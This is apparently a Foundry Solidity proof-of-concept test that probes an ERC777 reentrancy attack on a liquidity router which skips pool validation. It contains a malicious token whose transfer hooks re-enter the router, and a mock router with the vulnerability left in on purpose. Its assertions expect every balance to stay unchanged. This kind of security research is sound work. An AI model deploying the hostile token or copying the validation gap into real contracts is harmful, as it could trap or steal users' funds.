// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title ERC777 Reentrancy Attack PoC for Router Validation Gap
 * @notice Tests whether Router's lack of pool validation + ERC777 hooks = fund loss
 *
 * ATTACK THEORY:
 * 1. Attacker deploys malicious ERC777 token
 * 2. User calls Router.addLiquidity(maliciousToken, USDC, ...)
 * 3. Router transfers maliciousToken to precomputed pool address (doesn't exist)
 * 4. During transfer, ERC777 tokensReceived() hook is called
 * 5. Hook performs reentrant call to Router
 * 6. Reentrant call transfers more tokens before first call completes
 * 7. Original call's mint() reverts (no pool exists)
 * 8. QUESTION: Do transferred tokens get rolled back or stuck at address?
 */

// ============================================================================
// INTERFACES
// ============================================================================

interface IRouter {
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);

    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);

    function poolFor(address tokenA, address tokenB, address factory) external view returns (address);
}

interface IFactory {
    function getOrPrecomputeProxyAddress(address token0, address token1) external view returns (address);
    function isPool(address pool) external view returns (bool);
}

interface IERC1820Registry {
    function setInterfaceImplementer(address account, bytes32 interfaceHash, address implementer) external;
}

// ============================================================================
// MALICIOUS ERC777 TOKEN
// ============================================================================

contract MaliciousERC777 is Test {
    string public name = "Malicious ERC777";
    string public symbol = "EVIL777";
    uint8 public decimals = 18;
    uint256 public totalSupply;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    // ERC777 specific
    bytes32 private constant TOKENS_SENDER_INTERFACE_HASH =
        keccak256("ERC777TokensSender");
    bytes32 private constant TOKENS_RECIPIENT_INTERFACE_HASH =
        keccak256("ERC777TokensRecipient");

    address public immutable registry;
    address public attacker;
    IRouter public router;
    address public usdc;
    bool public attackActive;
    uint256 public reentrancyDepth;
    uint256 public maxReentrancyDepth = 1;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Sent(address indexed operator, address indexed from, address indexed to, uint256 amount, bytes data, bytes operatorData);
    event ReentrancyAttempt(uint256 depth, address from, address to, uint256 amount);
    event TokensTrapped(address poolAddress, uint256 amount);

    constructor(address _registry) {
        registry = _registry;
        totalSupply = 1000000 * 1e18;
        balanceOf[msg.sender] = totalSupply;
    }

    function setupAttack(address _router, address _usdc, address _attacker) external {
        router = IRouter(_router);
        usdc = _usdc;
        attacker = _attacker;
    }

    function activateAttack() external {
        attackActive = true;
    }

    function deactivateAttack() external {
        attackActive = false;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        return _transfer(msg.sender, to, amount, "", "");
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        allowance[from][msg.sender] -= amount;
        return _transfer(from, to, amount, "", "");
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function _transfer(
        address from,
        address to,
        uint256 amount,
        bytes memory userData,
        bytes memory operatorData
    ) internal returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");

        console.log("=== ERC777 Transfer ===");
        console.log("From:", from);
        console.log("To:", to);
        console.log("Amount:", amount);
        console.log("attackActive:", attackActive);
        console.log("reentrancyDepth:", reentrancyDepth);

        // Call tokensToSend hook on sender BEFORE transfer
        _callTokensToSend(msg.sender, from, to, amount, userData, operatorData);

        // Perform transfer
        balanceOf[from] -= amount;
        balanceOf[to] += amount;

        emit Transfer(from, to, amount);
        emit Sent(msg.sender, from, to, amount, userData, operatorData);

        // Call tokensReceived hook on recipient AFTER transfer
        // THIS IS WHERE THE REENTRANCY HAPPENS
        _callTokensReceived(msg.sender, from, to, amount, userData, operatorData);

        return true;
    }

    function _callTokensToSend(
        address operator,
        address from,
        address to,
        uint256 amount,
        bytes memory userData,
        bytes memory operatorData
    ) private {
        // Check if sender is attacker and attack is active
        if (from == attacker && attackActive && reentrancyDepth < maxReentrancyDepth) {
            console.log("\n!!! REENTRANCY ATTACK TRIGGERED (tokensToSend) !!!");
            _executeReentrancyAttack(from, to, amount);
        }
    }

    function _callTokensReceived(
        address operator,
        address from,
        address to,
        uint256 amount,
        bytes memory userData,
        bytes memory operatorData
    ) private {
        // If recipient is a precomputed pool address that doesn't exist,
        // we can't call it (no code), but we can still execute attack logic

        // Check if we're transferring to a non-existent pool and attack is active
        if (attackActive && reentrancyDepth < maxReentrancyDepth) {
            // Check if 'to' address has no code (precomputed address)
            uint256 codeSize;
            assembly { codeSize := extcodesize(to) }

            if (codeSize == 0) {
                console.log("\n!!! Tokens sent to address with NO CODE !!!");
                console.log("Potential trap address:", to);
                emit TokensTrapped(to, amount);

                // Even though tokens went to non-existent address,
                // try reentrancy from sender side
                if (from == attacker) {
                    console.log("!!! REENTRANCY ATTACK TRIGGERED (tokensReceived) !!!");
                    _executeReentrancyAttack(from, to, amount);
                }
            }
        }
    }

    function _executeReentrancyAttack(address from, address to, uint256 amount) private {
        reentrancyDepth++;
        emit ReentrancyAttempt(reentrancyDepth, from, to, amount);

        console.log("\n╔═══════════════════════════════════════╗");
        console.log("║   REENTRANCY ATTACK IN PROGRESS      ║");
        console.log("╚═══════════════════════════════════════╝");
        console.log("Depth:", reentrancyDepth);
        console.log("From:", from);
        console.log("To:", to);
        console.log("");

        try this._reentrantCall(to) {
            console.log("✓ Reentrant call succeeded");
        } catch Error(string memory reason) {
            console.log("✗ Reentrant call failed:", reason);
        } catch {
            console.log("✗ Reentrant call failed (no reason)");
        }

        reentrancyDepth--;
    }

    function _reentrantCall(address poolAddress) external {
        require(msg.sender == address(this), "Only self");

        console.log("\n--- Reentrant Call Executing ---");
        console.log("Target pool:", poolAddress);

        // ATTACK VECTOR 1: Try to call Router.removeLiquidity
        // This will transfer LP tokens to the pool (but pool doesn't exist)
        try router.removeLiquidity(
            address(this),  // tokenA (this malicious token)
            usdc,           // tokenB
            1000e18,        // liquidity (arbitrary)
            0,              // amountAMin
            0,              // amountBMin
            attacker,       // to
            block.timestamp + 1000 // deadline
        ) returns (uint256 amountA, uint256 amountB) {
            console.log("✓✓✓ removeLiquidity succeeded (UNEXPECTED!)");
            console.log("amountA:", amountA);
            console.log("amountB:", amountB);
        } catch Error(string memory reason) {
            console.log("removeLiquidity reverted:", reason);
        } catch {
            console.log("removeLiquidity reverted (no reason)");
        }

        // ATTACK VECTOR 2: Try another addLiquidity call
        // This creates nested state changes
        console.log("\n--- Attempting nested addLiquidity ---");
        try router.addLiquidity(
            address(this),  // tokenA (this malicious token)
            usdc,           // tokenB
            1000e18,        // amountADesired
            1000e6,         // amountBDesired
            0,              // amountAMin
            0,              // amountBMin
            attacker,       // to
            block.timestamp + 1000 // deadline
        ) returns (uint256 amountA, uint256 amountB, uint256 liquidity) {
            console.log("✓✓✓ Nested addLiquidity succeeded (UNEXPECTED!)");
            console.log("amountA:", amountA);
            console.log("amountB:", amountB);
            console.log("liquidity:", liquidity);
        } catch Error(string memory reason) {
            console.log("Nested addLiquidity reverted:", reason);
        } catch {
            console.log("Nested addLiquidity reverted (no reason)");
        }

        console.log("--- Reentrant Call Complete ---\n");
    }
}

// ============================================================================
// MOCK USDC (Normal ERC20)
// ============================================================================

contract MockUSDC {
    string public name = "USD Coin";
    string public symbol = "USDC";
    uint8 public decimals = 6;
    uint256 public totalSupply;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);

    constructor() {
        totalSupply = 1000000 * 1e6;
        balanceOf[msg.sender] = totalSupply;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        require(balanceOf[from] >= amount, "Insufficient balance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }
}

// ============================================================================
// MOCK ROUTER (Simplified version with vulnerability)
// ============================================================================

contract MockRouter is IRouter {
    address public defaultFactory;
    bool public hasReentrancyGuard;

    event AddLiquidityCall(address indexed user, address tokenA, address tokenB, uint256 amountA, uint256 amountB);
    event RemoveLiquidityCall(address indexed user, address tokenA, address tokenB, uint256 liquidity);
    event PoolAddressComputed(address indexed pool, bool exists);

    constructor(address _factory, bool _hasReentrancyGuard) {
        defaultFactory = _factory;
        hasReentrancyGuard = _hasReentrancyGuard;
    }

    function poolFor(address tokenA, address tokenB, address factory) public view returns (address) {
        if (factory == address(0)) factory = defaultFactory;
        return IFactory(factory).getOrPrecomputeProxyAddress(tokenA, tokenB);
    }

    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity) {
        require(block.timestamp <= deadline, "Expired");

        console.log("\n╔═══════════════════════════════════════╗");
        console.log("║      ROUTER.addLiquidity() CALLED    ║");
        console.log("╚═══════════════════════════════════════╝");
        emit AddLiquidityCall(msg.sender, tokenA, tokenB, amountADesired, amountBDesired);

        // Compute pool address (NO VALIDATION!)
        address pool = poolFor(tokenA, tokenB, defaultFactory);
        bool poolExists = IFactory(defaultFactory).isPool(pool);

        console.log("Pool address:", pool);
        console.log("Pool exists:", poolExists);

        emit PoolAddressComputed(pool, poolExists);

        // ⚠️ VULNERABILITY: No pool validation here!
        // Should check: require(IFactory(factory).isPool(pool), "Pool doesn't exist");

        amountA = amountADesired;
        amountB = amountBDesired;

        console.log("\n--- Starting Token Transfers ---");
        console.log("Transferring tokenA to pool...");

        // Transfer tokenA (THIS IS WHERE ERC777 HOOK TRIGGERS)
        _safeTransferFrom(tokenA, msg.sender, pool, amountA);

        console.log("✓ TokenA transfer complete");
        console.log("Transferring tokenB to pool...");

        // Transfer tokenB
        _safeTransferFrom(tokenB, msg.sender, pool, amountB);

        console.log("✓ TokenB transfer complete");
        console.log("--- Token Transfers Complete ---\n");

        // Try to mint LP tokens (WILL REVERT if pool doesn't exist)
        console.log("Attempting to mint LP tokens...");

        // Simulate FPMM.mint() call
        // In real scenario, this would be: liquidity = IFPMM(pool).mint(to);
        // But if pool doesn't exist, this reverts

        uint256 codeSize;
        assembly { codeSize := extcodesize(pool) }

        if (codeSize == 0) {
            console.log("✗✗✗ Pool has no code - mint() will revert!");
            revert("Pool doesn't exist");
        }

        // If pool exists, mint would succeed
        liquidity = amountA; // Simplified
        console.log("✓ LP tokens minted:", liquidity);
    }

    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB) {
        require(block.timestamp <= deadline, "Expired");

        console.log("\n╔═══════════════════════════════════════╗");
        console.log("║   ROUTER.removeLiquidity() CALLED    ║");
        console.log("╚═══════════════════════════════════════╝");
        emit RemoveLiquidityCall(msg.sender, tokenA, tokenB, liquidity);

        address pool = poolFor(tokenA, tokenB, defaultFactory);
        bool poolExists = IFactory(defaultFactory).isPool(pool);

        console.log("Pool address:", pool);
        console.log("Pool exists:", poolExists);

        // ⚠️ VULNERABILITY: No pool validation!

        // Would transfer LP tokens to pool, then call burn()
        // If pool doesn't exist, this fails

        uint256 codeSize;
        assembly { codeSize := extcodesize(pool) }

        if (codeSize == 0) {
            console.log("✗✗✗ Pool has no code - burn() will revert!");
            revert("Pool doesn't exist");
        }

        amountA = liquidity / 2;
        amountB = liquidity / 2;
    }

    function _safeTransferFrom(address token, address from, address to, uint256 amount) internal {
        // Simplified - just call transferFrom
        (bool success, bytes memory data) = token.call(
            abi.encodeWithSignature("transferFrom(address,address,uint256)", from, to, amount)
        );

        require(success && (data.length == 0 || abi.decode(data, (bool))), "Transfer failed");
    }
}

// ============================================================================
// MOCK FACTORY
// ============================================================================

contract MockFactory is IFactory {
    mapping(address => mapping(address => address)) public pools;
    mapping(address => bool) public isPool;

    uint256 public nextPoolAddress = 1000; // Simulated precomputed addresses

    function createPool(address token0, address token1, address poolAddress) external {
        (token0, token1) = token0 < token1 ? (token0, token1) : (token1, token0);
        pools[token0][token1] = poolAddress;
        pools[token1][token0] = poolAddress;
        isPool[poolAddress] = true;
    }

    function getOrPrecomputeProxyAddress(address token0, address token1) external view returns (address) {
        (token0, token1) = token0 < token1 ? (token0, token1) : (token1, token0);

        address pool = pools[token0][token1];
        if (pool != address(0)) {
            return pool;
        }

        // Return deterministic precomputed address (doesn't exist yet)
        uint256 hash = uint256(keccak256(abi.encodePacked(token0, token1)));
        return address(uint160(hash));
    }
}

// ============================================================================
// TEST CONTRACT
// ============================================================================

contract ERC777ReentrancyTest is Test {
    MaliciousERC777 public maliciousToken;
    MockUSDC public usdc;
    MockFactory public factory;
    MockRouter public router;

    address public attacker = makeAddr("attacker");
    address public user = makeAddr("user");

    function setUp() public {
        console.log("\n");
        console.log("════════════════════════════════════════════════════════════");
        console.log("  ERC777 REENTRANCY ATTACK POC - ROUTER VALIDATION GAP");
        console.log("════════════════════════════════════════════════════════════");
        console.log("");

        // Deploy mock ERC1820 registry (not needed for this simplified test)
        address mockRegistry = address(new MockUSDC()); // Just using any contract

        // Deploy contracts
        maliciousToken = new MaliciousERC777(mockRegistry);
        usdc = new MockUSDC();
        factory = new MockFactory();
        router = new MockRouter(address(factory), false); // No reentrancy guard

        // Setup
        maliciousToken.setupAttack(address(router), address(usdc), attacker);

        // Fund attacker
        vm.startPrank(address(this));
        maliciousToken.transfer(attacker, 100000e18);
        usdc.transfer(attacker, 100000e6);
        vm.stopPrank();

        // Attacker approves router
        vm.startPrank(attacker);
        maliciousToken.approve(address(router), type(uint256).max);
        usdc.approve(address(router), type(uint256).max);
        vm.stopPrank();

        console.log("✓ Setup complete");
        console.log("  Attacker:", attacker);
        console.log("  Malicious Token:", address(maliciousToken));
        console.log("  USDC:", address(usdc));
        console.log("  Factory:", address(factory));
        console.log("  Router:", address(router));
        console.log("");
    }

    function testReentrancyAttack() public {
        console.log("\n╔════════════════════════════════════════════════════════════╗");
        console.log("║                    ATTACK EXECUTION                        ║");
        console.log("╚════════════════════════════════════════════════════════════╝\n");

        // Get precomputed pool address
        address poolAddress = router.poolFor(address(maliciousToken), address(usdc), address(factory));
        bool poolExists = factory.isPool(poolAddress);

        console.log("Target Pool Address:", poolAddress);
        console.log("Pool Exists:", poolExists);

        uint256 codeSize;
        assembly { codeSize := extcodesize(poolAddress) }
        console.log("Code at pool address:", codeSize, "bytes");
        console.log("");

        // Record initial balances
        uint256 attackerTokenBefore = maliciousToken.balanceOf(attacker);
        uint256 attackerUsdcBefore = usdc.balanceOf(attacker);
        uint256 poolTokenBefore = maliciousToken.balanceOf(poolAddress);
        uint256 poolUsdcBefore = usdc.balanceOf(poolAddress);

        console.log("═══ INITIAL BALANCES ═══");
        console.log("Attacker maliciousToken:", attackerTokenBefore);
        console.log("Attacker USDC:", attackerUsdcBefore);
        console.log("Pool maliciousToken:", poolTokenBefore);
        console.log("Pool USDC:", poolUsdcBefore);
        console.log("");

        // Activate attack
        maliciousToken.activateAttack();

        // Execute attack
        vm.startPrank(attacker);

        console.log("🔴 INITIATING ATTACK: Router.addLiquidity()");
        console.log("══════════════════════════════════════════════════════════════\n");

        vm.expectRevert(); // We expect the transaction to revert

        router.addLiquidity(
            address(maliciousToken),  // tokenA (malicious ERC777)
            address(usdc),             // tokenB (normal ERC20)
            10000e18,                  // amountADesired
            10000e6,                   // amountBDesired
            0,                         // amountAMin
            0,                         // amountBMin
            attacker,                  // to
            block.timestamp + 1000     // deadline
        );

        vm.stopPrank();

        console.log("\n══════════════════════════════════════════════════════════════");
        console.log("🔴 ATTACK COMPLETE - Transaction Reverted");
        console.log("══════════════════════════════════════════════════════════════\n");

        // Check final balances
        uint256 attackerTokenAfter = maliciousToken.balanceOf(attacker);
        uint256 attackerUsdcAfter = usdc.balanceOf(attacker);
        uint256 poolTokenAfter = maliciousToken.balanceOf(poolAddress);
        uint256 poolUsdcAfter = usdc.balanceOf(poolAddress);

        console.log("═══ FINAL BALANCES ═══");
        console.log("Attacker maliciousToken:", attackerTokenAfter);
        console.log("Attacker USDC:", attackerUsdcAfter);
        console.log("Pool maliciousToken:", poolTokenAfter);
        console.log("Pool USDC:", poolUsdcAfter);
        console.log("");

        console.log("═══ BALANCE CHANGES ═══");
        console.log("Attacker maliciousToken delta:", int256(attackerTokenAfter) - int256(attackerTokenBefore));
        console.log("Attacker USDC delta:", int256(attackerUsdcAfter) - int256(attackerUsdcBefore));
        console.log("Pool maliciousToken delta:", int256(poolTokenAfter) - int256(poolTokenBefore));
        console.log("Pool USDC delta:", int256(poolUsdcAfter) - int256(poolUsdcBefore));
        console.log("");

        // CRITICAL CHECK: Are funds trapped?
        if (poolTokenAfter > poolTokenBefore || poolUsdcAfter > poolUsdcBefore) {
            console.log("🚨🚨🚨 CRITICAL: FUNDS TRAPPED AT NON-EXISTENT POOL! 🚨🚨🚨");
            console.log("Trapped maliciousToken:", poolTokenAfter - poolTokenBefore);
            console.log("Trapped USDC:", poolUsdcAfter - poolUsdcBefore);
            console.log("");
            console.log("✗✗✗ EVM ATOMICITY BROKEN - FUNDS LOST ✗✗✗");
        } else {
            console.log("✓✓✓ EVM ATOMICITY PRESERVED - FUNDS SAFE ✓✓✓");
            console.log("All transfers rolled back successfully");
        }

        console.log("");
        console.log("════════════════════════════════════════════════════════════");
        console.log("                    TEST COMPLETE");
        console.log("════════════════════════════════════════════════════════════\n");

        // Assertions
        assertEq(attackerTokenAfter, attackerTokenBefore, "Attacker token balance should be unchanged");
        assertEq(attackerUsdcAfter, attackerUsdcBefore, "Attacker USDC balance should be unchanged");
        assertEq(poolTokenAfter, poolTokenBefore, "Pool token balance should be unchanged");
        assertEq(poolUsdcAfter, poolUsdcBefore, "Pool USDC balance should be unchanged");
    }
}
